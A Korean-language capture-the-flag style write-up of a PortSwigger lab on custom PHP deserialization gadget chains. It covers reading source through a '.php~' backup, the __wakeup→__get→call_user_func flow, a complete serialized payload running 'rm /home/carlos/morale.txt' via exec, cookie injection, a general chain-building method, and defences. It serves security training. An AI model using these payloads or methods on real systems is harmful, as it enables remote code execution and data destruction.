# Lab: Developing a custom gadget chain for PHP deserialization

## 개요

- **난이도**: Expert
- **주제**: Insecure Deserialization — 커스텀 PHP 가젯 체인 / 매직 메서드(`__wakeup`, `__get`) / `call_user_func` RCE / 소스코드 노출(`.php~`)
- **링크**: https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-developing-a-custom-gadget-chain-for-php-deserialization

## 목표

소스코드를 확보해 **커스텀 PHP 가젯 체인**을 구성하고, 역직렬화를 트리거로 RCE 를 수행하여
`carlos` 홈 디렉터리의 `morale.txt` 를 삭제한다.

- 계정: `wiener:peter`
- 힌트: 파일명 뒤에 `~` 를 붙이면 에디터 백업(소스코드)을 읽을 수 있는 경우가 있다.

## 배경 개념 — PHP 매직 메서드와 커스텀 체인

```
[이 랩에서 사용하는 매직 메서드]
  __wakeup()  : unserialize() 로 객체가 복원될 때 자동 호출
  __get($name): 객체에 "존재하지 않는 속성" 을 읽으려 할 때 자동 호출

[커스텀 체인 개발의 핵심]
  "역직렬화 → 매직 메서드 자동 호출" 이 시작점.
  그 안에서 우리가 제어하는 속성이 다른 객체/메서드로 흘러가
  최종 sink(여기서는 call_user_func → exec)에 도달하는 경로를 소스에서 찾아낸다.
```

## 취약 지점 — 소스코드 분석

### 1단계 — 소스코드 확보

사이트가 `/cgi-bin/libs/CustomTemplate.php` 를 참조한다.
파일명 뒤에 `~` 를 붙여 백업 파일을 요청하면 소스를 읽을 수 있다.

```
GET /cgi-bin/libs/CustomTemplate.php~ HTTP/1.1
→ CustomTemplate, Product, DefaultMap 클래스 소스 확보
```

### 2단계 — 데이터 흐름 파악

```php
// 개념도 (소스코드에서 파악한 흐름)

class CustomTemplate {
    public $default_desc_type;
    public $desc;

    public function __wakeup() {
        // 복원 시 새로운 Product 생성
        new Product($this->default_desc_type, $this->desc);
    }
}

class Product {
    public function __construct($default_desc_type, $desc) {
        // default_desc_type 값을 "속성 이름" 으로 사용해 desc 에서 읽음
        $this->desc = $desc->$default_desc_type;   // ★ 핵심
    }
}

class DefaultMap {
    public $callback;

    public function __get($name) {
        // 존재하지 않는 속성을 읽으면 호출됨
        // $name = 접근하려던 (없는) 속성 이름
        return call_user_func($this->callback, $name);   // ★ sink
    }
}
```

```
[체인 성립 조건]
  CustomTemplate->desc = DefaultMap 객체 (callback = "exec")
  CustomTemplate->default_desc_type = "rm /home/carlos/morale.txt"

[실행 흐름]
  1) unserialize → CustomTemplate::__wakeup()
  2) new Product(default_desc_type, desc)
  3) $desc->$default_desc_type
     = $DefaultMap->{"rm /home/carlos/morale.txt"}   (없는 속성 접근)
  4) DefaultMap::__get("rm /home/carlos/morale.txt") 호출
     - $name = "rm /home/carlos/morale.txt"
  5) call_user_func("exec", "rm /home/carlos/morale.txt")
     → exec("rm /home/carlos/morale.txt")  ★ RCE
```

즉, `default_desc_type` 의 **값이 곧 실행할 명령이자 없는 속성 이름**이 되고,
그 이름이 `__get` 을 거쳐 `exec` 의 인자로 전달된다.

## 공격 단계

### 1단계 — 악성 직렬화 객체 구성

위 체인대로 `CustomTemplate` + `DefaultMap` 객체를 만든다.

```
O:14:"CustomTemplate":2:{
  s:17:"default_desc_type"; s:26:"rm /home/carlos/morale.txt";
  s:4:"desc"; O:10:"DefaultMap":1:{ s:8:"callback"; s:4:"exec"; }
}
```

```
[길이 검증]
  CustomTemplate        = 14
  default_desc_type     = 17
  rm /home/carlos/morale.txt = 26
  desc                  = 4
  DefaultMap            = 10
  callback              = 8
  exec                  = 4
```

### 2단계 — 인코딩 후 쿠키 주입

위 문자열을 **Base64 → URL 인코딩** 하여 세션 쿠키 값으로 넣는다.

```
Cookie: session=TzoxNDoiQ3VzdG9tVGVtcGxhdGUi...%3D%3D
```

### 3단계 — 전송

요청을 보내면 서버가 `unserialize` 하는 순간 체인이 실행되어
`/home/carlos/morale.txt` 가 삭제된다 → 랩 해결.

## 커스텀 PHP 가젯 체인 개발 방법론

```
[1] 소스 접근 확보
    - 백업 파일(`.php~`, `.bak`), VCS(.git), 디버그 파일, 에러 스택트레이스
    - (004 부록의 민감 정보 노출 기법과 동일)

[2] 자동 호출 진입점 찾기 (magic methods)
    - __wakeup / __unserialize : 역직렬화 시
    - __destruct                : 소멸 시
    - __toString                : 문자열 변환 시
    - __get / __call / __invoke : 속성/메서드 접근 시  ← 이 랩은 __get

[3] 제어 가능한 속성 → sink 경로 추적
    - 우리가 값을 넣는 속성이 함수 호출/파일/명령/DB 로 흐르는지
    - "사용자 제어 값이 속성 이름/함수 이름/인자로 쓰이는가" 가 포인트

[4] 직렬화 객체 수동 구성
    - 클래스명 길이, 속성명/값 길이(바이트), 타입 지정자를 정확히 맞춤
    - 중첩 객체(O:...)를 자연스럽게 연결

[5] 인코딩/전달
    - 대상이 기대하는 인코딩(Base64 → URL)에 맞춰 쿠키/파라미터로 전달

[6] 반복 자동화
    - 백업 소스의 다른 클래스로 체인 확장/변형 테스트
```

## 방어

```
[근본 원칙]
  신뢰할 수 없는 입력을 unserialize 하지 않는다.

[구체적 방어]
  1. 역직렬화 회피
     - 세션/상태는 서버 측 저장소 또는 서명된 JSON 등 데이터 전용 포맷 사용.

  2. 역직렬화 제한
     - unserialize($data, ['allowed_classes' => false]) 또는 허용 클래스 화이트리스트.
     - 위험 클래스가 오토로딩으로 로드되지 않도록.

  3. 매직 메서드 안전화
     - __wakeup/__destruct/__get 등에서 call_user_func/eval/exec/파일조작 등 sink 호출 금지.
     - 속성 값을 함수명/인자로 직접 사용하지 않는다.

  4. 소스/백업 비노출
     - `.php~`, `.bak`, `.git`, 디버그 파일을 웹루트에서 제거, 서버 레벨 차단.

  5. 무결성 보증
     - 불가피하면 서명(HMAC)으로 변조 탐지·거부, 키 안전 관리.

  6. 최소 권한/격리
     - 역직렬화 프로세스 권한 최소화, 파일/네트워크 접근 제한, 컨테이너 격리.
```

## 핵심 정리

- 노출된 백업 파일(`CustomTemplate.php~`)에서 `__wakeup` → `Product` 생성 → `__get` → `call_user_func` 로 이어지는 데이터 흐름을 찾았다.
- `default_desc_type` 을 실행할 명령이자 "없는 속성 이름" 으로, `desc` 를 `callback="exec"` 인 `DefaultMap` 으로 설정한 `CustomTemplate` 객체를 직렬화해 RCE 를 달성했다.
- 최종 페이로드: `O:14:"CustomTemplate":2:{s:17:"default_desc_type";s:26:"rm /home/carlos/morale.txt";s:4:"desc";O:10:"DefaultMap":1:{s:8:"callback";s:4:"exec";}}`
- 가젯 체인 개발의 핵심은 **소스 확보 → 매직 메서드 진입점 → 제어 속성이 sink 로 흐르는 경로 추적 → 직렬화 객체 수동 구성**이다.

## 배운 점

- PHP 커스텀 체인은 매직 메서드(`__wakeup`/`__get` 등)를 시작점으로, 제어 가능한 속성을 sink(`call_user_func` 등)까지 연결해 완성한다.
- "사용자 제어 값이 속성 이름/함수 이름/인자로 재사용되는" 코드 패턴이 위험하다.
- 소스코드 노출(백업 파일)은 체인 설계의 전제이며, 정보 노출이 곧 익스플로잇 가능성으로 직결된다.
- 방어의 핵심은 신뢰 불가 입력 역직렬화 금지 + `allowed_classes` 화이트리스트 + 매직 메서드 sink 제거 + 소스 비노출이다.

## 시리즈 총정리 (17. Insecure Deserialization)

| # | 유형 | 핵심 |
|---|------|------|
| 001 | 속성 변조 | `admin=b:1` 권한 상승 |
| 002 | 타입 변조 | PHP `==` type juggling(`0 == "str"`) 인증 우회 |
| 003 | 앱 기능 악용 | `avatar_link` 경로를 `unlink` 대상으로 |
| 004 | 임의 객체 주입 | `CustomTemplate::__destruct` → `unlink` |
| 005 | Java 기성 체인 | `ysoserial CommonsCollections4` RCE |
| 006 | PHP 서명+기성 | `SECRET_KEY` 유출 + `PHPGGC Symfony/RCE4` |
| 007 | Ruby 공개 체인 | `Marshal.load` + vakzz 범용 가젯 |
| 008 | Java 커스텀 | 소스 노출 → `ProductTemplate` SQLi 트리거 |
| 009 | PHP 커스텀 | `__wakeup`→`__get`→`call_user_func` RCE |

```
[관통하는 원칙]
  1) 신뢰할 수 없는 입력을 역직렬화하지 않는다.
  2) 세션/상태는 서버 측에 두거나 서명된 안전한 포맷을 쓴다.
  3) 불가피하면 클래스 화이트리스트 + 무결성 서명 + 엄격 타입 검사.
  4) 매직 메서드/readObject 등에서 위험한 sink 호출을 제거한다.
  5) 소스·백업·설정 노출을 막아 가젯 후보 정보를 숨긴다.

[식별 시그니처]
  PHP   : 문법 기반(`O:`, `a:`, `s:` ...) — 매직바이트 없음
  Java  : AC ED 00 05 / Base64 `rO0AB`
  Ruby  : 04 08 / Base64 `BAh`
  .NET  : 00 01 00 00 00 FF FF FF FF / Base64 `AAEAAAD`
  Python: 80 02/04/05 / Base64 `gAJ`/`gAS`
```
